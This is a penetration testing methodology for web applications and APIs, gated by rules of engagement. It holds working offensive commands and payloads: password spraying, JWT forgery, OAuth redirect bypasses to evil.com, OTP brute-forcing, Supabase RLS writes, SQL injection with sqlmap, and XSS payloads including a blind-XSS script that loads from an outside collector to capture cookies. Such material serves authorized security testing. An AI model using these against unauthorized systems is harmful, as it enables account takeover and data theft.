---
Document ID: DP-OP-RED-001
Title: Web Application & API Penetration Testing Methodology
Classification: C-3 RESTRICTED — Tier 1 Executive Operators only
Distribution: G. Dylan, Duke (Executive Directors)
Version: 1.0
---

# ┌─ C-3 RESTRICTED ─┐  DP-OP-RED-001  └─ C-3 RESTRICTED ─┘
# Web Application & API Penetration Testing Methodology

> Handling note: This document contains offensive tradecraft usable only inside a signed engagement. Every technique below is gated by Section 1. If Section 1 is not satisfied, do not proceed. This is a methodology, not a licence.

---

## 1. Rules of Engagement & Pre-Flight

This section is a **hard gate**, not a formality. No packet leaves the operator's machine until every item is green. Treat a failed check as a full stop, not a speed bump — an out-of-scope hit is the single fastest way to convert an engagement into a liability.

### 1.1 Authorization artifacts (all mandatory)

- [ ] **Signed SOW / MSA** on file, countersigned by a client signatory with authority to authorize testing of the named assets.
- [ ] **Rules of Engagement document** — the RoE, distinct from the contract. Specifies scope, windows, intensity, and stop conditions.
- [ ] **Authorization letter ("get-out-of-jail" letter)** carried by each operator for the engagement duration, naming the operator, the assets, and the client authorizing officer, with 24/7 contact.
- [ ] **Third-party authorization** where the target is cloud-hosted (AWS/GCP/Azure) or fronted by a CDN/WAF the client does not own. Confirm the provider's testing policy; most now permit customer-owned asset testing without prior notice, but DDoS-style and volumetric tests remain prohibited.

### 1.2 Scope definition

- [ ] **In-scope asset register** — exact FQDNs, IP ranges (CIDR), API base URLs, and mobile bundle IDs. Anything not on this list is out of scope by default.
- [ ] **Out-of-bounds register** — explicitly enumerated: shared infrastructure, third-party SaaS, payment processors, prod databases, specific admin panels. When ambiguous, it is out of scope.
- [ ] **Environment** — prod vs. staging. If prod, confirm in writing that the client accepts operational risk. Prefer staging for destructive-class tests (injection with write primitives, mass-assignment).
- [ ] **Credential sets** — confirm whether the test is black-box, grey-box (creds provided), or white-box (source + creds). For access-control work (Section 4) you need **at minimum two accounts per privilege tier**.

### 1.3 Operational constraints

- [ ] **Testing window** — dates and hours. Respect maintenance freezes.
- [ ] **Rate limits / intensity** — agree on request rates. Throttle automated tooling (`ffuf -rate`, `-p` delay) to the agreed ceiling.
- [ ] **Data handling** — PII/PHI/PCI must not be exfiltrated. Section 6 governs proof capture. Agree in advance what "sufficient proof" means for the client.
- [ ] **Destructive actions** — no `DROP`, no `DELETE` at scale, no persistence, no lateral movement beyond the app boundary unless the RoE explicitly authorizes post-exploitation.
- [ ] **Stop conditions & kill switch** — a single named client contact who can halt the test, and a named operator obligation to halt immediately on: discovery of active third-party compromise, evidence of real customer data at risk, or any indication the target is not client-owned.
- [ ] **Attribution** — source IP whitelisting where possible so the client's SOC can distinguish operator traffic from real adversaries. Provide the client the operator egress IPs before kickoff.

### 1.4 Pre-flight comms

- [ ] Kickoff email sent, engagement START logged with timestamp and operator identity.
- [ ] Deconfliction channel open with client SOC/blue team.
- [ ] Evidence vault initialized (encrypted, per Section 6).

**Go / No-Go:** All boxes green → proceed. Any red → hold and escalate to engagement lead.

---

## 2. Reconnaissance & Surface Mapping

Objective: build a complete, accurate picture of the in-scope attack surface with the lowest possible footprint, then confirm which discovered assets are actually in scope before touching them.

### 2.1 Passive enumeration (zero direct contact)

Certificate transparency is the highest-signal, lowest-noise starting point:

```bash
# crt.sh — subdomains from issued certs
curl -s "https://crt.sh/?q=%25.target.com&output=json" \
  | jq -r '.[].name_value' | sed 's/\*\.//g' | sort -u > passive_subs.txt
```

Aggregate passive sources:

```bash
subfinder -d target.com -all -silent -o subfinder.txt
assetfinder --subs-only target.com >> passive_subs.txt
amass enum -passive -d target.com -o amass_passive.txt
```

Historical URLs and parameters (excellent for finding dead API routes still live on the backend):

```bash
gau target.com | tee gau_urls.txt
waybackurls target.com | tee wayback_urls.txt
cat gau_urls.txt wayback_urls.txt | sort -u | grep -Ei '/api/|/v1/|/v2/|\.json|\?.*=' > candidate_endpoints.txt
```

Google/OSINT dorking for exposed surface — enumerate documents, admin panels, and index pages without touching the target:

```
site:target.com inurl:api
site:target.com ext:json | ext:xml | ext:sql | ext:env
site:target.com intitle:"index of"
site:*.target.com -www
```

### 2.2 Resolution and liveness

Resolve the passive set, then probe live hosts:

```bash
# Resolve
dnsx -l passive_subs.txt -a -resp -o resolved.txt

# Probe HTTP(S), capture tech, titles, status, CDN/WAF
httpx -l resolved.txt -sc -title -tech-detect -web-server -cdn \
  -follow-redirects -o live_hosts.txt
```

**Scope gate:** cross-reference `live_hosts.txt` against the in-scope register from §1.2. Delete anything not explicitly authorized before proceeding.

### 2.3 Active surface mapping

Port/service posture on authorized hosts (your standard flags):

```bash
nmap -sV -sC -Pn -v -oX web_scan.xml -iL in_scope_ips.txt
nmap -A -Pn -v <target> -oX scan2.xml
```

Technology fingerprinting:

```bash
whatweb -a 3 https://app.target.com
# plus Wappalyzer / built-in httpx -tech-detect output
```

### 2.4 Content & endpoint discovery

Directory/file discovery — tune wordlist to the fingerprinted stack:

```bash
feroxbuster -u https://app.target.com -w /usr/share/wordlists/SecLists/Discovery/Web-Content/raft-large-directories.txt -x php,json,bak,old -C 404,403 --rate-limit 50

ffuf -w /usr/share/wordlists/SecLists/Discovery/Web-Content/api/api-endpoints.txt \
  -u https://app.target.com/FUZZ -mc 200,201,401,403,405 -rate 50
```

Virtual host / subdomain fuzzing (your `-H "Host: FUZZ"` pattern generalizes well):

```bash
ffuf -c -u https://target.com/ -H "Host: FUZZ.target.com" \
  -w /usr/share/wordlists/SecLists/Discovery/DNS/subdomains-top1million-20000.txt \
  -fs <baseline_size> -http2
```

### 2.5 JavaScript source mining (primary API-discovery vector for SPAs)

Modern web apps are single-page frontends; the API map lives in the bundled JS. Pull every script, extract endpoints and secrets:

```bash
# Collect JS
cat live_hosts.txt | gau | grep -Ei '\.js(\?|$)' | sort -u > js_files.txt

# Extract endpoints/paths
cat js_files.txt | while read u; do
  python3 linkfinder.py -i "$u" -o cli
done | sort -u > js_endpoints.txt

# Regex-hunt for keys, tokens, cloud identifiers
nuclei -l js_files.txt -t http/exposures/ -t http/token-spray/ -silent
```

Grep patterns worth running against downloaded JS: `apikey`, `api_key`, `Bearer`, `AKIA` (AWS keys), `AIza` (Google keys), `firebaseio.com`, `supabase.co`, `s3.amazonaws.com`, `graphql`.

### 2.6 API specification discovery

Probe for machine-readable API definitions — a single hit here collapses hours of guesswork:

```
/swagger.json      /swagger/v1/swagger.json     /openapi.json
/api-docs          /v2/api-docs                 /swagger-ui.html
/graphql           /graphiql                    /.well-known/openid-configuration
/rest/v1/          /api/schema/                 /redoc
```

For any recovered OpenAPI/Swagger doc, import directly into Burp (or Postman) to build the full request corpus. For GraphQL, attempt introspection:

```bash
curl -s -X POST https://api.target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{__schema{types{name fields{name}}}}"}' | jq
```

### 2.7 Cloud storage bucket enumeration

Enumerate object storage tied to the target across providers. Test both existence and public/anonymous read/write.

```bash
# Multi-cloud sweep
cloud_enum -k target -k target-com -k targetcorp -l cloud_results.txt

# AWS S3 — permission check
aws s3 ls s3://target-assets --no-sign-request
aws s3 cp s3://target-assets/testfile.txt . --no-sign-request   # read
# GCS
gsutil ls -r gs://target-static/                                 # anon list
# Azure blob
curl -s "https://targetstatic.blob.core.windows.net/?comp=list" # container enum
```

Naming conventions to fuzz: `target-`, `-prod`, `-dev`, `-backup`, `-uploads`, `-assets`, `-media`, `-logs`. Record any anonymous `list`, `read`, or (critically) `write` primitive — a writable bucket is often a direct path to stored XSS or supply-chain compromise.

**Recon deliverable:** a consolidated, in-scope asset map — hosts, endpoints, API specs, auth surfaces, storage — feeding directly into Sections 3–5.

---

## 3. Authentication & Session Assault

Objective: defeat, forge, or bypass the mechanisms that establish and maintain identity.

### 3.1 Pre-attack: map the auth flow

Before firing anything, diagram the flow in Burp: login endpoint, token issuance, refresh mechanism, logout, MFA challenge, password reset. Identify token type (opaque session cookie vs. JWT vs. OAuth bearer) — this determines the entire attack path below.

### 3.2 Credential attacks

Respect lockout policy from the RoE. Enumerate valid usernames first (via differential responses), then spray a small password set wide rather than brute one account deep.

**User enumeration** via response-oracle differential (your ffuf signup/login pattern):

```bash
ffuf -w /usr/share/wordlists/SecLists/Usernames/Names/names.txt \
  -X POST -d "email=FUZZ@target.com&password=x" \
  -H "Content-Type: application/x-www-form-urlencoded" \
  -u https://app.target.com/login -mr "no account found"
```

**Password spray** (one password, many users, respecting lockout thresholds):

```bash
ffuf -w valid_users.txt:U \
  -X POST -d "email=U&password=Winter2024!" \
  -H "Content-Type: application/json" -u https://api.target.com/auth/login \
  -fc 401 -rate 10
```

Oracle signals: distinct status codes, response length deltas (`-fs`), timing differences, or verbatim error strings ("invalid password" vs. "no such user").

### 3.3 JWT assault

Decode first — inspect header and claims:

```bash
echo "<jwt>" | jwt_tool -                 # jwt_tool decodes and flags weaknesses
# or manually:
echo "<header_b64>" | base64 -d | jq
```

Attack matrix:

**(a) `alg:none` / algorithm stripping.** Set header `"alg":"none"`, strip the signature (keep the trailing dot), submit. If accepted, forge arbitrary claims (`"role":"admin"`).

```bash
jwt_tool <token> -X a          # alg:none exploit mode
```

**(b) RS256 → HS256 key confusion.** If the server verifies asymmetrically but can be coerced into HMAC, sign a forged token with the *public key* as the HMAC secret:

```bash
jwt_tool <token> -X k -pk public.pem
```

**(c) Weak HMAC secret.** For HS256 tokens, crack the signing secret offline, then forge freely:

```bash
hashcat -m 16500 jwt.txt /usr/share/wordlists/rockyou.txt
# on hit:
jwt_tool <token> -S hs256 -p "<cracked_secret>" -T   # tamper + re-sign
```

**(d) `kid` injection.** The `kid` header may be used in a file path or SQL lookup. Test path traversal (`"kid":"../../../../dev/null"` → empty key → sign with empty secret) and SQLi in `kid`.

**(e) `jku` / `x5u` SSRF + key substitution.** If the header points to a remote JWKS URL, host your own key set and redirect `jku` to it, signing the token with your matching private key.

**(f) Claim abuse.** Test whether `exp` is enforced (submit expired tokens), whether `alg` is pinned, and whether the server validates the token audience/issuer. Also test **token confusion across services** — a token minted for a low-priv service accepted by a high-priv one.

### 3.4 Session cookie assault

- **Attributes:** confirm `Secure`, `HttpOnly`, `SameSite` on every session cookie. Missing `HttpOnly` chains directly to XSS session theft (Section 5).
- **Entropy/predictability:** collect 50+ session IDs (Burp Sequencer) and assess randomness. Sequential or timestamp-derived IDs are forgeable.
- **Fixation:** capture the pre-auth session ID; if it is not rotated on successful login, the session is fixable.
- **Invalidation:** log out, then replay the old cookie. If the backend still honors it, session invalidation is broken. Repeat for password-change and MFA-enable events (all should nuke existing sessions).
- **Scope:** verify cookie `Domain`/`Path` are not over-broad (e.g., set on the apex domain and leaked to a subdomain you can influence).

### 3.5 OAuth 2.0 / OIDC misconfiguration

- **`redirect_uri` manipulation.** The highest-yield OAuth bug. Test open-redirect and validation bypasses on the callback:
  - Appended path: `https://app.target.com/callback/../evil`
  - Subdomain/host confusion: `https://app.target.com.evil.com/callback`
  - Path/param smuggling: `redirect_uri=https://app.target.com/callback?next=https://evil.com`
  - If the token or `code` lands on an attacker-controllable URL, it is a full account-takeover primitive.
- **`state` parameter.** Absent or unvalidated `state` = OAuth CSRF (attacker binds their account to victim session). Confirm `state` is present, unpredictable, and verified server-side.
- **Token leakage via `Referer`.** Check whether `access_token`/`code` in the URL leaks to third-party analytics/CDNs through the `Referer` header.
- **Implicit flow / PKCE downgrade.** If the client supports the deprecated implicit flow or accepts requests missing `code_challenge`, attempt to strip PKCE and intercept the code.
- **Scope escalation.** Request broader scopes than the UI offers and see if the authorization server grants them.

### 3.6 MFA bypass

Test in this order:

1. **Flow bypass (most common).** After password step, attempt to navigate directly to the post-auth landing endpoint, skipping the MFA challenge. If the backend issues a full session before MFA verification, it is bypassed.
2. **Response manipulation.** Intercept the MFA verification response; flip `{"verified":false}` → `true`, or `403`→`200`. Backends that trust the client-side result fail here.
3. **OTP brute-force.** If the OTP endpoint lacks rate limiting or attempt-count enforcement, brute the 4–6 digit space:
   ```bash
   ffuf -w <(seq -w 000000 999999) -X POST \
     -d '{"otp":"FUZZ"}' -H "Content-Type: application/json" \
     -H "Authorization: Bearer <interim_token>" \
     -u https://api.target.com/auth/mfa/verify -fc 401 -rate 100
   ```
   Also test whether the same OTP is re-usable, and whether a new code invalidates prior codes.
4. **Backup / recovery code weakness.** Enumerate recovery-code format and entropy; test whether codes are single-use.
5. **"Remember this device" token replay.** Steal/forge the trust cookie; test whether it is bound to device fingerprint or is a portable bearer.
6. **Reset-flow bypass.** Password reset that logs the user straight in, or that does not re-trigger MFA, defeats the whole control.

---

## 4. Authorization & Access Control

Objective: access data and functions the authenticated identity should not reach. This is the single highest-impact bug class in modern APIs — and requires the **two-account-per-tier** setup from §1.2.

### 4.1 Tooling setup

Configure Burp with **Autorize** (or **AuthMatrix**). Log in as the **low-privilege** account, then feed it the **high-privilege** session so it automatically replays every request under the lower identity and flags any that succeed. This turns manual access-control testing into a continuous background sweep.

### 4.2 IDOR — Insecure Direct Object Reference

Systematic hunt:

1. **Inventory object references.** Catalog every identifier the app exposes: `?user_id=`, `/orders/1042`, `/documents/{uuid}`, `account=`, filenames, base64/hex-encoded IDs. Decode encoded ones.
2. **Sequential enumeration.** For integer IDs, walk the range with your low-priv account and observe whether other tenants' objects return:
   ```bash
   ffuf -w <(seq 1000 2000) -u https://api.target.com/orders/FUZZ \
     -H "Authorization: Bearer <low_priv_token>" -mc 200 -rate 30
   ```
3. **GUID/UUID references.** "Unguessable" is not "authorized." Harvest UUIDs leaked elsewhere (other endpoints, JS, referrer, emails) and replay them cross-account. A UUID is an obscurity control, not an access control.
4. **HTTP method swap.** An endpoint may enforce authz on `GET` but not `PUT`/`DELETE`/`PATCH`. Replay each object across all verbs.
5. **Parameter pollution & wrapping.** Try `id=self&id=victim`, JSON arrays `"id":[self,victim]`, and duplicate params to confuse server-side authz.
6. **Mass-assignment adjacency.** On object *creation/update*, inject fields the UI hides: `"owner_id":<victim>`, `"tenant_id":<other>`, `"user_id":<victim>`.

Confirmation standard: the low-priv account must retrieve or mutate data provably belonging to the *other* seeded account (matched by a marker value you planted). Never enumerate real customer records — see §6.

### 4.3 Row-Level Security (RLS) bypass — PostgREST / Supabase

Modern REST stacks (Supabase, PostgREST) enforce authorization as Postgres RLS policies rather than app-layer checks. The API exposes tables **directly**, so RLS gaps are directly reachable.

**(a) Anon-key surface.** The public `anon` key is embedded in the frontend (recover it from JS, §2.5). With it, hit tables directly and see what RLS *doesn't* protect:

```bash
curl -s "https://<project>.supabase.co/rest/v1/profiles?select=*" \
  -H "apikey: <ANON_KEY>" \
  -H "Authorization: Bearer <ANON_KEY>" | jq
```

If this returns rows beyond the caller's own, RLS is missing or misscoped on that table.

**(b) Filter manipulation.** PostgREST exposes operator-rich query filters. Test whether RLS is bypassable by shifting the predicate:

```
?id=eq.<victim_id>
?user_id=neq.<self_id>          # everything that isn't me
?role=eq.admin
?select=*,related_table(*)      # traverse into embedded resources
```

Embedded-resource joins (`select=*,orders(*)`) are a classic gap: the parent table may be RLS-protected while the embedded child is not.

**(c) Write-path RLS.** `INSERT`/`UPDATE`/`PATCH` policies are frequently weaker than `SELECT`. Attempt to write rows scoped to another tenant:

```bash
curl -s -X PATCH "https://<project>.supabase.co/rest/v1/profiles?id=eq.<victim>" \
  -H "apikey: <ANON_KEY>" -H "Authorization: Bearer <user_jwt>" \
  -H "Content-Type: application/json" -H "Prefer: return=representation" \
  -d '{"is_admin": true}'
```

**(d) RPC / stored-function exposure.** PostgREST exposes Postgres functions at `/rest/v1/rpc/<fn>`. Enumerate them (from the OpenAPI doc at the API root) and test each for missing `SECURITY DEFINER` guards or authz checks:

```bash
curl -s "https://<project>.supabase.co/rest/v1/" -H "apikey: <ANON_KEY>" | jq '.paths | keys'
curl -s -X POST "https://<project>.supabase.co/rest/v1/rpc/<function>" \
  -H "apikey: <ANON_KEY>" -H "Content-Type: application/json" -d '{}'
```

**(e) service_role key leakage.** The `service_role` key **bypasses all RLS**. Grep every JS bundle, mobile binary, `.env`, config endpoint, and error trace for it. A leaked `service_role` key is a full database compromise — the most severe finding possible in this stack. Capture proof and stop; do not exfiltrate.

### 4.4 Vertical privilege escalation (Tier 3 → Tier 1)

1. **Forced browsing to privileged functions.** Enumerate admin routes (`/admin`, `/api/admin/*`, `/internal/*`) as a low-priv user. If function-level authz is missing, the endpoint responds. Confirm with Autorize.
2. **Role manipulation.** Test role assignment via mass-assignment on profile update (`"role":"admin"`, `"is_staff":true`, `"tier":1`), on registration, and on any "invite/team" flow.
3. **UI-only enforcement.** Where the admin button is merely hidden client-side, replay the underlying request directly. Client-side gating is not authorization.
4. **Privilege-carrying tokens.** Re-examine JWT claims (§3.3) — a mutable `role`/`scope`/`tier` claim plus any signing weakness = instant vertical escalation.
5. **JWT/session confusion across tiers.** Present a Tier-3 token to Tier-1 endpoints and vice-versa; test whether the tier boundary is actually enforced per-request or only at login.

Confirmation standard: perform one **benign, reversible** privileged action (read an admin-only config value, list users) that unambiguously proves elevated access. Do not create backdoor admin accounts or alter production state.

---

## 5. Injection & Data Exfiltration

Objective: prove injection primitives with minimal, controlled impact. Establish presence and reach; do **not** bulk-dump.

### 5.1 SQL injection — PostgREST / REST API context

PostgREST-style APIs don't take raw SQL, but injection surfaces still exist wherever user input reaches a query: RPC function arguments, `LIKE`/`ilike` filter values, `order` parameters, and any custom function that concatenates SQL.

**(a) Detection in filter/order params.** The `order` parameter and text filters are common injection points in hand-rolled query builders behind the REST layer:

```
?order=id.asc,(select 1)
?name=ilike.*'*                 # break the string context
?select=id&order=(case when (1=1) then id else name end)
```

Watch for `500`/`400` with Postgres error text (`unterminated quoted string`, `syntax error at or near`) — an error-based oracle.

**(b) RPC argument injection.** Where an RPC wraps dynamic SQL, its arguments are the injection point:

```bash
curl -s -X POST "https://api.target.com/rest/v1/rpc/search_users" \
  -H "apikey: <ANON_KEY>" -H "Content-Type: application/json" \
  -d '{"term": "x'"'"' OR 1=1--"}'
```

**(c) Boolean-based blind confirmation.** Compare truthy vs. falsy predicates:

```
term=x' AND '1'='1     → baseline result set
term=x' AND '1'='2     → empty / different
```

**(d) Time-based blind confirmation** (Postgres):

```
term=x'; SELECT pg_sleep(5)--
```

A consistent 5-second delay confirms execution.

**(e) Automated confirmation and controlled proof with `sqlmap`.** Capture the request in Burp, save to file, and run against the specific parameter — your standard workflow, tuned for Postgres and for *proof only*:

```bash
# Save the raw request as req.txt, then:
sqlmap -r req.txt -p term --dbms=postgresql --batch --level=3 --risk=2 \
  --technique=BEST --current-user --current-db --is-dba
```

For proof, retrieve **schema and one benign marker**, never customer tables:

```bash
sqlmap -r req.txt -p term --dbms=postgresql --batch --tables
# then a single, non-sensitive value to demonstrate read:
sqlmap -r req.txt -p term --dbms=postgresql --batch \
  -D public -T <benign_table> --dump --stop 1
```

Stop at demonstration. Do not `--dump-all`. Record the exact command and the single retrieved marker for the report (§6).

### 5.2 Cross-Site Scripting (XSS)

**(a) Reflected — locate reflections.** Inject a unique canary into every parameter and grep responses for unencoded reflection:

```
?q=dp3cho1337
```

Find `dp3cho1337` reflected raw in HTML, an attribute, JS, or a URL context. The context dictates the break-out payload.

**(b) Context-appropriate break-out payloads:**

| Context | Test payload |
|---|---|
| HTML body | `<script>alert(document.domain)</script>` |
| HTML attribute | `"><img src=x onerror=alert(document.domain)>` |
| Inside `<script>` | `';alert(document.domain);//` |
| Inside event handler | `alert(document.domain)` |
| URL / `href` | `javascript:alert(document.domain)` |

Use a **polyglot** to sweep multiple contexts in one shot:

```
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert(document.domain))//
```

**(c) Stored XSS.** Plant a canaried payload in every persistence sink — profile fields, comments, filenames, uploaded metadata, support tickets, webhook labels — then verify execution in the rendering context (including admin panels, where stored XSS becomes a Tier-1 escalation vector via §4.4).

**(d) DOM-based XSS.** Trace tainted sources (`location.hash`, `location.search`, `document.referrer`, `postMessage`) to dangerous sinks (`innerHTML`, `document.write`, `eval`, `setTimeout(str)`, jQuery `.html()`). Confirm with a source→sink payload rather than a server round-trip.

**(e) Blind XSS.** For inputs that render in contexts you can't see (admin dashboards, log viewers, internal tooling), plant an out-of-band callback payload and wait for the beacon:

```html
"><script src="https://<your-collector>/x.js"></script>
```

Use a hosted collector (XSS Hunter–style) so the callback captures the executing origin, cookies (if non-`HttpOnly`), and DOM — proving impact without you ever seeing the page.

**(f) CSP evaluation.** Pull the `Content-Security-Policy` header and assess bypassability: `unsafe-inline`, `unsafe-eval`, wildcard/overly-broad `script-src`, whitelisted CDNs hosting known JSONP/gadget endpoints. A weak CSP downgrades many "mitigated" reflections back to exploitable.

### 5.3 Exfiltration discipline

Injection findings are proven by **capability**, not by volume. The moment a read/exec primitive is confirmed and one benign marker is retrieved, stop. Bulk exfiltration of real records is out of bounds under §1.3 and adds legal exposure without adding evidentiary value.

---

## 6. Evidence Capture

Objective: produce a report that is reproducible, severity-ranked, and clean — proving impact without ever handling more sensitive data than necessary.

### 6.1 Evidence vault

- All artifacts land in a single **encrypted** engagement vault (e.g., a VeraCrypt volume or age-encrypted archive), never in cloud sync, chat, or email.
- Per-finding folder: `DP-OP-RED-001/findings/<id>/` containing request/response pairs, screenshots, the exact command run, and the timeline.
- Log every finding with a UTC timestamp and the operator identity for chain of custody.

### 6.2 Per-finding record (required fields)

For each finding capture:

1. **Title & class** (e.g., "IDOR — cross-tenant order read").
2. **Affected asset** — exact URL/endpoint/parameter.
3. **Severity** — CVSS 3.1 vector string + score, plus business-context rating.
4. **Reproduction steps** — numbered, copy-pasteable, including the seeded account identities used.
5. **Proof** — the *minimal* request/response pair demonstrating impact, with sensitive values redacted (see §6.3).
6. **Impact statement** — what an unauthorized adversary achieves.
7. **Remediation** — specific, actionable fix (e.g., "enforce RLS `USING (auth.uid() = user_id)` on `public.profiles`; revoke `anon` `SELECT`").

### 6.3 Data minimization & redaction

This is the operator's core discipline, not an afterthought:

- **Prove with markers, not with real data.** Wherever possible, plant your own canary records and demonstrate cross-access against *those*, so the proof contains no real customer PII.
- **Redact at capture time.** Mask PII/PHI/PCI in screenshots and saved responses before they enter the vault — blur account numbers, emails, tokens, names. Keep enough context to prove the vuln, nothing more.
- **One marker, not the table.** For injection/IDOR, a single retrieved benign value plus the schema is sufficient proof. Never store bulk dumps.
- **Secrets handling.** If you recover a live credential (a `service_role` key, an API secret), record only its location, a partial fingerprint (first/last 4 chars), and evidence it is live — never the full secret in the report. Flag it to the client for immediate rotation via the deconfliction channel.

### 6.4 Cleanup

- Remove any canary records, test accounts, and planted payloads you created (especially stored XSS payloads and mass-assigned fields) — coordinate with the client so their data stays clean.
- Confirm no persistence, no residual shells, no altered production config.
- Log engagement STOP with UTC timestamp.

### 6.5 Reporting standard

- Executive summary (risk posture, headline findings) → prioritized findings (by severity) → detailed per-finding records → remediation roadmap → methodology/scope appendix.
- Every claim traceable to a captured artifact.
- Deliver over an encrypted channel to the named client authorizing officer only. The report inherits **C-3 RESTRICTED** classification until formally handed off.

---

## Appendix A — Operator Quick Reference

```
Recon:    subfinder | assetfinder | amass | dnsx | httpx | gau | linkfinder | nuclei | cloud_enum
Content:  ffuf | feroxbuster | whatweb
Auth:     jwt_tool | hashcat -m 16500 | Burp Sequencer
Authz:    Burp Autorize / AuthMatrix
Injection: sqlmap (-p, --dbms=postgresql, --stop 1) | XSS Hunter collector
Proxy:    Burp Suite (spec import, Repeater, Intruder)
```

## Appendix B — Go/No-Go One-Liner

> Signed RoE + authorization letter on file, asset confirmed in the in-scope register, testing window open, egress IP whitelisted, evidence vault initialized, stop-condition contact live. Any one missing → HOLD.

---
# ┌─ END OF DOCUMENT ─┐  DP-OP-RED-001 · v1.0 · C-3 RESTRICTED  └─ END OF DOCUMENT ─┘
